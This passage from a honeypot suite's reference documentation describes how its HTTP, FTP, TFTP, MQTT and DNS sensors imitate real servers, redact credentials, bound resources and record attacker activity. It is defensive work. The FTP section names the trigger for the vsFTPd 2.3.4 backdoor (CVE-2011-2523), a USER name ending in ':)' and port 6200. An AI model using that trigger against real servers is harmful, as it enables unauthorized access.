  sends a file carries its name as `metadata.http_upload`, which does not set the flag. The classes
  and the optional monitor mode behind an existing web server are in
  [../operations/http-monitor-proxy.md](../operations/http-monitor-proxy.md). With
  `PROPOLIS_HTTP_UPSTREAM` set the sensor does not answer at all: it forwards every request to that
  server, records the same two events, and presents one proxy identity
  (`crates/sensor-http/src/forward.rs#handle_connection`;
  [../operations/http-in-path-proxy.md](../operations/http-in-path-proxy.md)).
  Credentials are cut out of `path`, `query` and `body_preview` before they are
  stored: the value of every password-like parameter (url-encoded, JSON at any
  depth, XML and XML-RPC, multipart) becomes `<redacted>` while the parameter names
  and usernames stay (`crates/sensor-http/src/redact.rs#redact_body`,
  `crates/sensor-http/src/redact.rs#redact_target`). An `Authorization` or
  `Proxy-Authorization` header is recorded as its scheme (`auth_scheme`,
  `proxy_auth_scheme`, or `<redacted>` for a value with no scheme word) plus, for
  `Basic` and `Digest`, the username (`auth_username`, `proxy_auth_username`),
  never the password or token
  (`crates/sensor-http/src/redact.rs#redact_authorization`); a `Cookie` header is
  recorded as `cookie` with every value replaced
  (`crates/sensor-http/src/redact.rs#redact_cookie`). Any event where a value was
  replaced carries `credentials_redacted: true`; the key is absent otherwise. The
  policy is [../security/sample-and-credential-privacy.md](../security/sample-and-credential-privacy.md#credential-handling). Caps: request line
  8192, header block 16384, body capture 65536 (`crates/sensor-http/src/handler.rs#MAX_REQUEST_LINE_LEN`, `crates/sensor-http/src/handler.rs#MAX_HEADER_BLOCK`, `crates/sensor-http/src/handler.rs#MAX_BODY_CAPTURE`). The header block
  counts every byte up to and including its blank line, empty or malformed lines included, and
  is never buffered past 16384 bytes; a block that has not ended by then gets nginx's
  `400 Bad Request` "Request Header Or Cookie Too Large" page
  (`crates/sensor-http/src/handler.rs#NGINX_494_HTML`). Header values are read out of the block
  when the event is built, so a request holds its block once and nothing per line (a line nginx
  would skip as invalid, such as a lone `:`, costs its bytes only). A declared body is read to
  its end before the reply (the first 65536 bytes kept, the rest drained); the event
  records `body_size` (bytes received), `body_declared`, `body_complete` and
  `truncated`. A body over nginx's 1 MB `client_max_body_size` gets nginx's 413 before
  any of it is read; a client that hangs up before its declared body has arrived gets
  no reply, as nginx gives none, and the event says `body_complete: false`.
- **Bounds:** common defaults except **`max_concurrent` 512** (higher than the
  others, `crates/sensor-http/src/main.rs#DEFAULT_MAX_CONCURRENT`). Besides each read's own
  timeout, the whole header block must arrive within the idle timeout (60 s) of its first byte,
  as nginx's `client_header_timeout` times a whole header, and the whole body within the idle
  timeout of the header's end (`crates/sensor-http/src/handler.rs#BoundedReader`); a request cut
  this way is closed unanswered, and one cut in its body is recorded with `body_complete: false`.
  nginx times a body per read (`client_body_timeout`) instead; the whole-body limit is this
  sensor's, so a byte a minute cannot hold a request's buffers for the whole 600 s
  `max_duration`. A request therefore holds its buffers for at most the read timeout plus twice
  the idle timeout, 150 s at the defaults. Each connection's heap is
  charged to the session memory pool, 70% of the unit's `MemoryMax` shared by both listeners
  (`crates/sensor-http/src/lib.rs#SESSION_MEMORY_POOL_BYTES`); a session the pool asks to let go
  is ended at its next read, or at once while it waits for its peer (one ended in its body is
  recorded with `body_complete: false`, unanswered). The arithmetic is in
  [capacity planning](../operations/capacity-planning.md#http-sensor-worst-case-memory).
- **HTTPS (optional):** when `PROPOLIS_HTTP_TLS_BIND` is set, a second implicit-TLS listener in the
  same process serves the same nginx persona and writes the same `events.jsonl`
  (`crates/sensor-http/src/lib.rs#start_test_server_tls`). No client certificate is requested.
  The handshake is cut at the read timeout; a failed or stalled handshake, including plaintext sent
  to the TLS port, is dropped with a debug log and emits no event. Every event from a TLS session,
  the connection event and each request event, carries `"tls": true`; the key is absent, not false,
  on the plain listener (`crates/sensor-http/src/handler.rs#connection_event`). After each response the
  handler flushes and shuts the stream down, which sends `close_notify` over TLS as nginx does.
  Fail-closed: the sensor refuses to start (exit 1, before any bind) on a half-configured or
  unusable cert and key pair, and the key must be mode `0600`; an OS bind failure of the TLS
  listener stops the plain listener and exits 1. Cert and key without `PROPOLIS_HTTP_TLS_BIND` load
  and validate, start no TLS listener, and log one warning. Rules and variables are in
  [environment-variables.md](environment-variables.md); the operator view is
  [../operations/networking-tls.md](../operations/networking-tls.md#sensor-tls-attacker-facing-listeners).
- **Capture:** no login, no spool. **The POST body is captured only as a truncated
  preview in metadata**, with its credentials redacted, never stored as a file.
- **Emits:** `honeypot_connection`, `honeypot_command_exec`.

### sensor-ftp

Impersonates **vsFTPd 2.3.4** (conventional port 21), the release with the CVE-2011-2523 backdoor.
The backdoor itself is not emulated: a `USER` name ending in `:)` is recorded like any other, and
nothing listens on port 6200.

- **Behavior** (`handler.rs`): banner `220 (vsFTPd 2.3.4)`. Verbs
  (case-insensitive, including the PASV/EPSV and LIST/NLST distinctions: lowercase `pasv`
  gets the 227 reply and lowercase `nlst` the bare-names listing,
  `crates/sensor-ftp/src/handler.rs#handle_connection`): USER→331, PASS→login event + 230 (password
  dropped), SYST→`215 UNIX Type: L8`, FEAT, PWD/CWD, TYPE (validated), SIZE/MDTM
  (canned `readme.txt`, 4096 bytes), REST, PASV/EPSV (opens a passive data listener
  on the control interface), LIST/NLST (canned listing), STOR (captures upload →
  `honeypot_malware_upload`), RETR→550, PORT/EPRT→502 (**active mode unimplemented - never dials out**), QUIT, NOOP, unknown→500.
  A data transfer is reported the way it ended: no data connection within the idle
  timeout → `425 Failed to establish connection.` (LIST and STOR alike); the client
  closing the data connection → `226`; a STOR whose data connection goes quiet or
  fails part way → `426 Failure reading network stream.` with the fragment still
  captured and `complete: false` in the event; a STOR the sensor stops reading at the
  drain cap → `451 Failure writing to local file.`.
- **Passive-data hijack defense** (`data_peer_matches`, `crates/sensor-ftp/src/handler.rs#data_peer_matches`, `crates/sensor-ftp/src/handler.rs#handle_connection`): a
  passive data connection whose source IP differs from the control connection's is
  refused with `425 Security: bad IP connecting.`, preventing off-path attribution
  poisoning (historical fix, commits `94a62ae1`, `016721e1`).
- **Caps:** `MAX_STOR_BODY = 10_000_000` (a larger STOR keeps the prefix, drains up
  to `MAX_STOR_DRAIN` more to measure it, and emits `truncated`/`wire_size` - see
  [events-and-signals](events-and-signals.md#sampleref)), login
  sanitized cap 255.
- **Spool:** 10&nbsp;MB / 100&nbsp;MB, hand-off queue 64 (`crates/sensor-ftp/src/lib.rs#SPOOL_MAX_FILE_SIZE`, `crates/sensor-ftp/src/lib.rs#SPOOL_GLOBAL_BUDGET`, `crates/sensor-ftp/src/lib.rs#CAPTURE_QUEUE_SIZE`, `crates/sensor-ftp/src/lib.rs#start_test_server`).
- **Bounds:** common defaults, `max_concurrent` 256.
- **Parked control channel:** the handler does not read the control socket while a LIST or STOR
  waits for its data connection or a STOR receives, nor while it writes a reply, so what the
  client sends meanwhile waits in the kernel, charged to the unit's cgroup and outside the capture
  budget. Each accepted control socket, plain or implicit TLS, has its receive and send buffers
  fixed at 16 KiB, which Linux stores as 32 KiB a direction, before the banner
  (`crates/sensor-ftp/src/handler.rs#CONTROL_SOCKET_BUFFER_BYTES`,
  `crates/sensor-framework/src/listener.rs#clamp_socket_buffers`); a socket that cannot be
  clamped is closed. Every reply write, the listing sent on a data connection and the final
  shutdown are bounded by the idle timeout, and a reply that is not written in time ends the
  session (`crates/sensor-ftp/src/handler.rs#write_line`): a client that never reads its replies
  used to hold its connection slot until `max_duration`. Data connections are not clamped; the
  sensor reads a STOR as fast as it arrives.
- **FTPS and AUTH TLS (optional):** `PROPOLIS_FTP_TLS_CERT` and `PROPOLIS_FTP_TLS_KEY` together
  enable AUTH TLS on the plain listener (21); `PROPOLIS_FTP_TLS_BIND` adds an implicit-TLS (FTPS,
  990) listener that needs the pair, where the handshake comes before the banner. Both run in one
  process, write one `events.jsonl` and share one capture hand-off and capture memory budget
  (`crates/sensor-ftp/src/lib.rs#start_listeners`); 990 exists only when its bind is set. No
  client certificate is requested. Rules, in the order the handler checks them
  (`crates/sensor-ftp/src/handler.rs#handle_connection`):
  - With no pair configured, AUTH, PBSZ and PROT get the unchanged `500 Unknown command.`, and
    FEAT omits `AUTH SSL`, `AUTH TLS`, `PBSZ` and `PROT`. With the pair, FEAT lists them.
  - AUTH inside TLS (implicit, or after an upgrade) gets `503 Bad sequence of commands.`. On a
    plain session `AUTH TLS`, `AUTH TLS-C`, `AUTH SSL` and `AUTH TLS-P` are accepted (the mechanism
    is case-insensitive); any other mechanism gets `504 Unknown AUTH type.`.
  - Bytes the client sent behind the AUTH line (already buffered when it is read) are refused
    before any `234`: one `honeypot_command_exec` event with `command` `AUTH`, `starttls_refused`
    `pipelined_plaintext` and `pipelined_bytes` (the count; the injected bytes are never captured
    or interpreted), then `504 Pipelined commands after AUTH TLS refused.`, a stream shutdown and
    the end of the session. The event is plaintext-phase and carries no `"tls"` key.
  - Otherwise `234 Proceed with negotiation.`, then the handshake bounded by the read timeout
    (`crates/sensor-framework/src/tls.rs#upgrade_buffered`). A failed handshake ends the session
    with no plaintext fallback. The upgrade then resets the session as REIN would: the username,
    the login state, PBSZ, PROT and any open passive listener are discarded, so a USER sent in
    cleartext does not carry into the protected session and the client must log in again; the
    per-connection captured-byte count is kept.
  - PBSZ is accepted only inside TLS and answers `200 PBSZ set to 0.` whatever the argument;
    on a plain control channel it gets `503 Bad sequence of commands.`. PROT needs TLS and a
    prior PBSZ, otherwise `503 Bad sequence of commands.`; then `PROT C` gets `200 PROT now Clear.`,
    `PROT P` gets `200 PROT now Private.`, `PROT S` and `PROT E` get `536 PROT not supported.`
    and anything else `504 Bad PROT command.`.
  - After `PROT P` the passive data connection is wrapped in TLS, but only after the data peer
    passed the same source-IP check as a plaintext transfer (`data_peer_matches`), so an off-path
    connector never reaches the handshake. The data handshake is bounded by the read timeout and a
    failed or stalled one gets `425 Failed to establish connection.`. LIST and NLST send the
    listing and then close the data stream (`close_notify` on TLS). STOR over `PROT P` is captured
    and spooled exactly like plaintext (same caps, same `honeypot_malware_upload` event), and a
    data connection closed without a `close_notify` counts as the end of the file, as vsftpd
    tolerates it (`crates/sensor-ftp/src/handler.rs#protect_data`).
  - Connection, login and upload events from a session whose **control channel** is TLS carry
    `"tls": true`; the key is absent, not false, on plain sessions
    (`crates/sensor-ftp/src/handler.rs#tag_tls`). Data-channel protection (`PROT`) does not
    change the tag, and the connection event of a plain session that later upgrades stays
    untagged. Passwords are never captured, TLS or not. QUIT sends `221` then a stream shutdown
    (`close_notify` on TLS).
  - An implicit handshake that fails or stalls is dropped with a debug log and emits no event.
  - Fail-closed: the sensor refuses to start (exit 1, before any bind) on a half-configured or
    unusable pair, a TLS bind without a pair, or an unparseable TLS bind, and the key must be
    mode `0600`; an OS bind failure on any listener stops the others and exits 1. A pair with no
    TLS bind is not an error: it enables AUTH TLS and opens no 990 listener. Variables and the
    full rules are in [environment-variables.md](environment-variables.md); the operator view is
    [../operations/networking-tls.md](../operations/networking-tls.md#sensor-tls-attacker-facing-listeners).
- **Emits:** `honeypot_connection`, `honeypot_login_attempt`,
  `honeypot_malware_upload`, and `honeypot_command_exec` (only the pipelined-AUTH-TLS refusal).

### sensor-tftp

A TFTP (RFC 1350) honeypot on UDP, conventional port 69. It is one of two sensors that
answer over UDP, so its reply surface is bounded in code and **it is off until an
operator sets `PROPOLIS_TFTP_BIND`**: with no bind it logs the error, exits 1 and binds
nothing (`crates/sensor-tftp/src/main.rs#load_config`).

- **Sockets.** A request socket on the configured bind only receives. Each valid RRQ or
  WRQ moves to a fresh ephemeral socket bound on the same local IP, as the RFC specifies
  (`crates/sensor-tftp/src/guarded.rs#Transfer`). Malformed datagrams and stray
  DATA/ACK/ERROR packets on the request socket are dropped with no reply and no event
  (`crates/sensor-tftp/src/handler.rs#classify`).
- **Reads are never served.** An RRQ in a valid mode gets one ERROR 1 "File not found"
  (at most 19 bytes), then silence. An unsupported mode, and any WRQ in `mail` or an
  unknown mode, gets ERROR 4. No DATA packet can be built: the protocol module has no
  DATA builder (`crates/sensor-tftp/src/protocol.rs#error`).
- **Writes are acknowledged and captured.** A WRQ in `netascii` or `octet` mode gets
  ACK 0, then lock-step ACKs for each in-order DATA block (fixed 512-byte blocks, no
  option negotiation). A duplicate of the previous block is re-ACKed and not stored
  again. Out-of-order blocks, block 0 and stray packets get no reply. The transfer ends
  on the first short block (complete), a peer ERROR, the body cap (ERROR 3), the idle
  timeout, the packet cap, or `max_duration`; whatever arrived is captured either way,
  with `complete: false` unless the final short block was received
  (`crates/sensor-tftp/src/handler.rs#UploadCapture`). Every TFTP event, the upload
  included, arrives over UDP, so it is stored and counted but adds nothing to its source's
  score ([established and forgeable events](scoring-and-feed.md#established-and-forgeable-events)).
- **Anti-amplification.** Every send goes through one `send_to`, behind a byte budget
  that refuses any packet which would take bytes sent past bytes received from the
  peer, the request datagram included (`crates/sensor-tftp/src/guarded.rs#ByteBudget`).
  There is no retransmission, because that would be a send with nothing new received.
  A spoofed request therefore reflects strictly fewer bytes than the spoofer sent: the
  reply to an 8-byte request is at most 8 bytes, to a 4-byte request none.
- **Source pinning.** The transfer socket sends only to the exact (ip, port) the
  request came from and drops any packet from another source without counting it or
  resetting the idle clock.
- **Source check.** A request from an unspecified, broadcast or multicast address (IPv4-mapped
  IPv6 judged as the IPv4 it maps) or from a source port in
  `crates/sensor-framework/src/reply_source.rs#REFLECTIVE_SOURCE_PORTS` (0, echo 7, daytime 13,
  qotd 17, chargen 19, time 37) gets no transfer socket and no packet at all, not even the first
  ERROR or ACK 0. It is still recorded, with a `suppress_reason` of `unroutable_source` or
  `reflective_source_port` (`crates/sensor-tftp/src/handler.rs#Sensor::handle_request`). The
  check is the one `sensor-dns` uses
  (`crates/sensor-framework/src/reply_source.rs#check_reply_source`), and the transfer's send
  re-runs it before the byte budget (`crates/sensor-tftp/src/guarded.rs#Transfer::send`).
- **Rate limit** (`crates/sensor-framework/src/rate_limit.rs#ReplyRateLimiter`, wired in
  `crates/sensor-tftp/src/lib.rs#serve`). The byte budget stops amplification, not reflection
  itself: without a rate limit one spoofer can make the sensor send a victim one ERROR per
  request at line rate. Every datagram on the request socket, before it is parsed, takes a token
  from its source network's bucket (the IPv4 /24, IPv4-mapped IPv6 included, or the IPv6 /56) and
  from a global bucket, with the same defaults as `sensor-dns`: 5 per second with a burst of 10
  per network and 1000 per second with a burst of 2000 in total (`PROPOLIS_TFTP_REPLY_*`, see
  [environment-variables.md](environment-variables.md)). A datagram over either budget gets no
  reply and no event of its own; it is counted in its network's summary and one `rate_limited`
  event per network is written when its 10-second window ends (see Emits), with the same tables,
  eviction, overflow summary and 2-second shutdown flush as `sensor-dns`. Malformed datagrams are
  charged too, so a junk flood is summarized rather than invisible. The DATA, ACK and ERROR
  packets of a running transfer arrive on its own ephemeral socket and are not charged: the
  transfer is already pinned to one peer and answers only within that peer's byte budget.
- **Bounds.** The rate limit above; `max_concurrent` permits and the per-source admission cap (a
  request past either is dropped unanswered), per-transfer read/idle timeout, `max_duration`
  (dropping the transfer keeps what arrived), a packet cap derived from the body cap, and a
  retained-body cap of `PROPOLIS_TFTP_MAX_CAPTURED_BYTES` (default 1_000_000, at most
  `MAX_BODY_HARD_CAP` = 10_000_000, `crates/sensor-tftp/src/handler.rs#MAX_BODY_HARD_CAP`).
  A WRQ that never delivers a byte is recorded only as a probe, not as an empty upload. A zero or
  unparseable bound or rate aborts startup.
- **Spool:** 10&nbsp;MB / 100&nbsp;MB, hand-off queue 64
  (`crates/sensor-tftp/src/lib.rs#SPOOL_GLOBAL_BUDGET`, `crates/sensor-tftp/src/lib.rs#CAPTURE_QUEUE_SIZE`,
  `crates/sensor-tftp/src/lib.rs#start_test_server`). The body is never executed,
  served or interpreted; `netascii` uploads are stored as the raw bytes received.
- **Emits:** `honeypot_connection` per RRQ/WRQ the sensor handles (protocol `udp`, metadata
  `protocol_label`, `filename`, `mode`, `direction` of `rrq` or `wrq`, all sanitized, and
  `suppress_reason` when the source check refused it) and `honeypot_malware_upload` (protocol
  `udp`, standard upload metadata). Both share one session id per transfer. A request dropped by
  the per-source cap or the `max_concurrent` pool gets no event, only a `warn` log line at
  power-of-two totals. Rate-limited datagrams produce one `honeypot_connection` (protocol `udp`,
  `query_status` `rate_limited`) per source network per window, the same event `sensor-dns`
  writes (`crates/sensor-framework/src/rate_limit.rs#rate_limited_event`): `source_ip` is the
  first address seen from the network in the window, and the metadata carries `protocol_label`
  `tftp`, `transport` `udp`, `source_prefix` (CIDR, or `overflow`), `suppressed_count`,
  `suppressed_bytes` (each datagram counted up to the 1024-byte receive buffer,
  `crates/sensor-tftp/src/handler.rs#RECV_BUFFER`), `per_source_limited`, `global_limited`,
  `first_seen`, `last_seen`, `window_secs`, up to 8 sanitized `samples` of `"<rrq|wrq>
  <filename>"` (or `malformed`), and `distinct_sources` (counted up to 32, with
  `distinct_sources_capped` set beyond that). All TFTP events are `authenticated=false` (TFTP has
  no authentication). `wan_ip` resolves against the bind address, so a wildcard bind has the same
  attribution limit as the catch-all's UDP path.

### sensor-mqtt

An MQTT honeypot on TCP, conventional port 1883. It records metadata for every PUBLISH and
additionally spools a PUBLISH payload that passes the shared `looks_binary` gate
(`crates/sensor-mqtt/src/handler.rs#on_publish`). It is **off until an
operator sets `PROPOLIS_MQTT_BIND`**: with no bind it logs the error, exits 1 and binds
nothing (`crates/sensor-mqtt/src/main.rs#load_config`). It speaks MQTT 3.1
(`MQIsdp` level 3), 3.1.1 (`MQTT` level 4) and 5.0 (`MQTT` level 5), accepts any credential
on every connection (the deliberate low-interaction choice: it is what lets the
post-CONNECT SUBSCRIBE and PUBLISH recon through, and every CONNECT is logged, so a
brute-force run across connections is captured), and relays nothing: no message a client
publishes is ever delivered to a subscriber, retained, or forwarded. The one message it sends is its
own version, `mosquitto version 2.0.11`, once per SUBSCRIBE that selects `$SYS/broker/version`
(`crates/sensor-mqtt/src/handler.rs#BROKER_VERSION`). No outbound socket is opened, and nothing
is executed. A binary PUBLISH payload is quarantined through the framework capture hand-off,
under the process-wide capture-memory budget, and never run.

- **Packets answered.** CONNECT (CONNACK accept `20 02 00 00`; for level 5
  `20 03 00 00 00`: ack flags 0, reason `0x00`, empty properties), SUBSCRIBE (SUBACK granting
  `min(requested, 1)` per filter, `0x80` for an invalid filter, `0x8F` in 5.0; the 5.0 SUBACK
  is the packet id, an empty properties byte, then one reason per filter), UNSUBSCRIBE
  (UNSUBACK; in 5.0 the packet id, an empty properties byte and a `0x00` reason per filter),
  PUBLISH (QoS 0 silent, QoS 1 PUBACK, QoS 2 PUBREC then PUBCOMP on PUBREL; the 5.0 acks use
  the short form with an implied success reason, which the spec allows), PINGREQ (PINGRESP),
  and in 5.0 only AUTH (answered with AUTH reason `0x00`, no properties, and logged as a
  `command` `AUTH` with its `reason_code` and `auth_method`). A 5.0 PUBACK, PUBREC or PUBCOMP
  is parsed and ignored, since the sensor never sends a PUBLISH. DISCONNECT closes. Every
  other type, a reserved fixed-header flag violation (SUBSCRIBE/UNSUBSCRIBE/PUBREL need
  `0b0010`, the rest `0`), a second CONNECT, any packet before CONNECT, and (before 5.0)
  AUTH, PUBACK, PUBREC or PUBCOMP close the connection without a reply
  (`crates/sensor-mqtt/src/handler.rs#Session`).
- **CONNECT.** The protocol name and level must pair as `MQIsdp`/3 or `MQTT`/4 or `MQTT`/5;
  any other pair, the reserved connect-flag bit, a will-QoS or will-retain without a will,
  will-QoS 3, or (before 5.0) a password flag without a username flag is malformed and closes
  the connection, recorded as a malformed connection event (see below). The password is read
  only to reach the end of the payload and is dropped; it never reaches an event or the log
  (`crates/sensor-mqtt/src/handler.rs#parse_connect`).
- **MQTT 5.0 properties.** A properties block is a varint byte length and then that many
  bytes of identifier and typed value. It is parsed strictly inside its declared length with
  checked indexing, reads at most `MAX_PROPERTIES` = 64 properties, and keeps at most
  `MAX_LOGGED_USER_PROPERTIES` = 16 user properties (`user_property_count` counts them all)
  (`crates/sensor-mqtt/src/handler.rs#parse_properties`). A malformed, unknown or
  over-count property stops the block and sets `properties_parse_error` on the event; the
  packet is not failed and the payload boundary stays exact, because the cursor lands on the
  declared block end. Only a declared length that does not fit in the packet is malformed.
  Session-Expiry-Interval, Receive-Maximum, Maximum-Packet-Size, Topic-Alias-Maximum,
  Request-Response-Information, user properties and the Authentication-Method name are
  decoded; Authentication-Data is a credential and, like the password, is read to advance
  the parser and dropped, never stored or logged. A 5.0 PUBLISH payload is the remainder
  after its properties block, and a Topic Alias is recorded as `topic_alias` and never
  resolved. Levels 3 and 4 have no properties blocks.
- **Keepalive.** After CONNECT the per-read idle wait is `min(idle_timeout, 1.5 x
  keepalive)`; a keepalive of 0 leaves `idle_timeout` in charge, as a real broker's
  keepalive-off does (`crates/sensor-mqtt/src/handler.rs#keepalive_idle`).
- **Parser bounds.** The remaining-length varint is at most four bytes (a fifth continuation
  byte closes the connection). A packet declaring more than `MAX_PACKET_BYTES` = 262144 bytes
  is refused on the declaration alone, before any body is read
  (`crates/sensor-mqtt/src/handler.rs#MAX_PACKET_BYTES`). The body is read up to the declared
  length in 8 KiB steps into a buffer that at most doubles and never grows past the declaration,
  so memory grows with bytes actually received, never with what is merely declared
  (`crates/sensor-mqtt/src/handler.rs#read_body`). A connection ends after `MAX_PACKETS` = 1024
  packets (`crates/sensor-mqtt/src/handler.rs#MAX_PACKETS`), at `max_captured_bytes` total bytes
  read, on the first-byte `read_timeout` and per-read `idle_timeout`, or at `max_duration`.
- **Session memory.** The binary installs the session accounting allocator and runs each
  connection, plain or TLS, in its own accounted scope, as the shell sensors do: a body still
  arriving is the session's heap, charged to a pool of 30% of `MemoryMax` shared by every
  session of both listeners. With both listeners the per-session floor is 157,286 bytes, so while
  the pool is full a PUBLISH body past 128 KiB (131,072 bytes; the buffer then doubles to
  262,144) is not captured: its session is ended with `end_reason` `memory_limit`. A session
  the pool cannot hold is ended, whether it is reading a
  body or waiting for the next packet, and a connection that cannot get a slot is closed before
  anything is answered. A PUBLISH declaring 256 KiB and sent most of the way used to hold that
  much heap until the idle timeout; hundreds of them on the TLS listener were half of what
  OOM-killed the unit. See
  [capacity planning](../operations/capacity-planning.md#session-memory-sensor-ssh-sensor-telnet-sensor-adb-sensor-mqtt).
- **Replies to a peer that does not read.** The handler does not read while it writes a reply,
  and a SUBACK carries one byte per filter, so SUBSCRIBEs a peer never reads block the write
  while what the peer sends next waits in the kernel. Each accepted socket has its receive and
  send buffers fixed at 16 KiB, stored by Linux as 32 KiB a direction, before the first read
  (`crates/sensor-mqtt/src/handler.rs#SOCKET_BUFFER_BYTES`); a socket that cannot be clamped is
  closed. A reply, and the closing shutdown, get `REPLY_WRITE_TIMEOUT` = 5 s (never more than
  the idle timeout) before the session ends (`crates/sensor-mqtt/src/handler.rs#REPLY_WRITE_TIMEOUT`),
  and the packet's body is dropped before the write.
- **Emits:** `honeypot_connection` at accept; `honeypot_login_attempt`
  (`authenticated=true`; `client_id`, `username` (empty when anonymous), `protocol_level`,
  `keepalive`, `clean_session`, and `will_topic` and `will_payload_len` when a will is set;
  for level 5 also `auth_method`, `session_expiry`, `receive_max`, `max_packet_size`,
  `topic_alias_max`, `request_response_info` and `user_properties` (name and value pairs,
  first 16) when present; never the password or the authentication data);
  `honeypot_command_exec` with `command` `SUBSCRIBE` (`topics` and `qos`
  for the first 32 filters, `topic_count` for all) or `PUBLISH` (`topic`, `qos`, `retain`,
  `dup`, `payload_len`, a `payload_preview` of at most 256 bytes as sanitized text or as hex
  when the prefix has non-UTF-8 or control bytes (`payload_preview_encoding` says which), and
  `payload_sha256` over the whole payload), or `AUTH` (5.0 only). Every attacker string is
  lossy-decoded, passed through `sanitize_value` and capped at 255 characters; no event
  carries a sample except the one below.
- **Binary PUBLISH capture.** When a PUBLISH payload passes `looks_binary`, the metadata
  event above is still emitted and the payload is also spooled, emitting a
  `honeypot_malware_upload` event (`crates/sensor-mqtt/src/handler.rs#capture_job`) whose
  metadata carries `topic`, `qos`, `retain`, `dup`, `capture_reason` =
  `binary_publish_payload` and, in 5.0, `topic_alias`. The sample is named after the
  sanitized, bounded topic (or `mqtt-publish-<session id>` when the topic is empty). A text
  or control payload stays metadata-only.
- **Malformed first packet.** A connection that sent bytes but whose first packet was
  malformed or not a CONNECT (a bad remaining length, an oversize declaration, a truncated or
  invalid CONNECT, a wrong fixed-header flag, a non-CONNECT first packet) emits a second
  `honeypot_connection` event with `malformed=true`, a `reason`, `bytes_seen`, and
  `first_bytes_hex`, at most 32 wire bytes as hex, never raw text
  (`crates/sensor-mqtt/src/handler.rs#malformed_observation`). A connection that sent
  nothing, and a malformed packet after a successful CONNECT, add no such event.
- **Session end.** Every connection ends with one `honeypot_session_end` event
  (`authenticated=false`; `packets`, `publishes`, `subscribes`, `bytes_in`, `duration_ms`
  and the `client_id` when a CONNECT was seen, plus `end_reason` `memory_limit` when the session
  memory pool ended it) (`crates/sensor-mqtt/src/handler.rs#Session::end_observation`). It is not emitted when
  `max_duration` cancels the handler, because the listener drops the handler future.
- **Bounds:** common defaults, `max_concurrent` 256, per-source admission cap. Strict
  parsing: a zero or unparseable bound aborts startup. Only a binary PUBLISH payload is spooled
  (see above); a text payload is never spooled.
- **MQTT over TLS (optional):** when `PROPOLIS_MQTT_TLS_BIND` is set, a second implicit-TLS
  (MQTTS) listener in the same process serves the same persona and writes the same
  `events.jsonl` (`crates/sensor-mqtt/src/lib.rs#start_tls_listener`). MQTT 3.1, 3.1.1 and 5.0
  all work over it. No STARTTLS exists and no client certificate is requested. The handshake is
  cut at the read timeout; a failed or stalled handshake, including plaintext sent to the TLS
  port, is dropped with a debug log and emits no event. Every event from a TLS session, the
  connection event, the login attempt, each command event, the malformed-first-packet event, the
  `honeypot_malware_upload` event and the session-end event, carries `"tls": true`; the key is
  absent, not false, on the plain listener (`crates/sensor-mqtt/src/handler.rs#stamp_tls`).
  Binary-PUBLISH spooling, the capture-memory budget and the shutdown drain apply identically
  over TLS: the plain and TLS listeners share one capture hand-off, one budget and one drain
  (`crates/sensor-mqtt/src/lib.rs#new_capture_handoff`). Replies are flushed, and every session
  ends with a stream shutdown, which sends `close_notify` on TLS and a FIN on a plain
  connection (the plain listener now closes its side cleanly too; no new event or reply
  results). No refusal replies are added. Fail-closed: the sensor refuses to start (exit 1,
  before any bind) on a half-configured or unusable cert and key pair, and the key must be mode
  `0600`; an OS bind failure of the TLS listener stops the plain listener and exits 1. Cert and
  key without `PROPOLIS_MQTT_TLS_BIND` load and validate, start no TLS listener, and log one
  warning. Rules and variables are in [environment-variables.md](environment-variables.md); the
  operator view is
  [../operations/networking-tls.md](../operations/networking-tls.md#sensor-tls-attacker-facing-listeners).

### sensor-dns

A DNS honeypot with three surfaces: UDP and TCP on the one `PROPOLIS_DNS_BIND` address
(conventional port 53) and, optionally, DNS over TLS (RFC 7858, conventional port 853). It is
**off until an operator sets `PROPOLIS_DNS_BIND`**: with no bind it logs the error, exits 1 and
binds nothing (`crates/sensor-dns/src/main.rs#load_config`). UDP and TCP are bound together
or not at all: UDP is bound first but not served until TCP binds on the same port, and if either
bind fails the sensor exits 1 with nothing left listening
(`crates/sensor-dns/src/lib.rs#start_test_server`). It serves no records: every query that parses
gets the same REFUSED reply, and it never resolves, forwards, or looks anything up.

- **Parsing** (`crates/sensor-dns/src/protocol.rs#parse_query`). Checks run in a fixed order and
  the first failure rejects the message: shorter than the 12-byte header (`short_header`), QR set
  (`response_inbound`: a response arriving inbound is never answered, so two DNS honeypots cannot
  loop), a non-zero opcode such as NOTIFY or UPDATE (`opcode`), QDCOUNT other than 1
  (`qdcount`), then the question: a compression pointer (`compression_pointer`; no pointer is
  ever followed), an extended or reserved label type (`bad_label`), a name over 255 wire bytes
  (`name_too_long`), or a name, type or class running past the end (`truncated_question`).
  Last, any answer record, or any authority record (`answer_or_authority_present`), except that
  an IXFR over TCP may carry the one SOA authority record RFC 1995 requires: exactly one
  authority record, of type SOA. Any other authority type is `answer_or_authority_present`, and
  an authority record that does not parse is `malformed_authority`. The EDNS scan never
  rejects: it walks at most 8 additional records for an OPT, skipping owner-name pointers
  without following them and holding each owner name to 255 wire bytes, root byte included, and
  records two OPT records, a non-root OPT owner, an unparseable additional record or an option
  running past its data as `edns_malformed`. At most 16 option codes are kept; option data is
  never stored (an ECS option carries a third party's subnet). The qname is rendered in RFC 1035
  master-file form, so every byte survives as printable ASCII (`\.`, `\\`, `\DDD`).
- **The one reply** (`crates/sensor-dns/src/protocol.rs#refused_reply`): the query's own header
  rewritten in place (ID kept, QR set, opcode 0, AA/TC/RA/Z/AD clear, RD and CD copied, RCODE 5
  REFUSED, QDCOUNT 1, other counts 0) followed by the first question copied verbatim, nothing
  appended. Its length is the end of the question, never more than the query, so on UDP **bytes
  sent never exceed bytes received**. AXFR and IXFR get the same REFUSED. No OPT record is
  returned even when the query had one; that is a known fingerprint, since a real EDNS responder
  returns an OPT [inferred].
- **UDP send guard.** Before the crate's single `send_to`
  (`crates/sensor-dns/src/guarded.rs#ReplySocket`), `crates/sensor-dns/src/guarded.rs#reply_gate`
  refuses to answer an unspecified, broadcast or multicast source, a source port in
  `crates/sensor-framework/src/reply_source.rs#REFLECTIVE_SOURCE_PORTS` (0, echo 7, daytime 13,
  qotd 17, chargen 19, time 37), both through
  `crates/sensor-framework/src/reply_source.rs#check_reply_source`, which `sensor-tftp` shares,
  and any reply a byte budget
  seeded with the query length would refuse.
  Such a query is still recorded, with `query_status` `suppressed` and a `suppress_reason`
  (`reflective_source_port`, `unroutable_source`, `byte_budget`). A rejected datagram gets no
  reply; a datagram shorter than a header gets neither a reply nor an event.
  `crates/sensor-dns/tests/integration.rs#never_amplifies_static_check` keeps the send site and
  the TCP write site to one each.
- **UDP rate limit** (`crates/sensor-framework/src/rate_limit.rs#ReplyRateLimiter`). Bounding
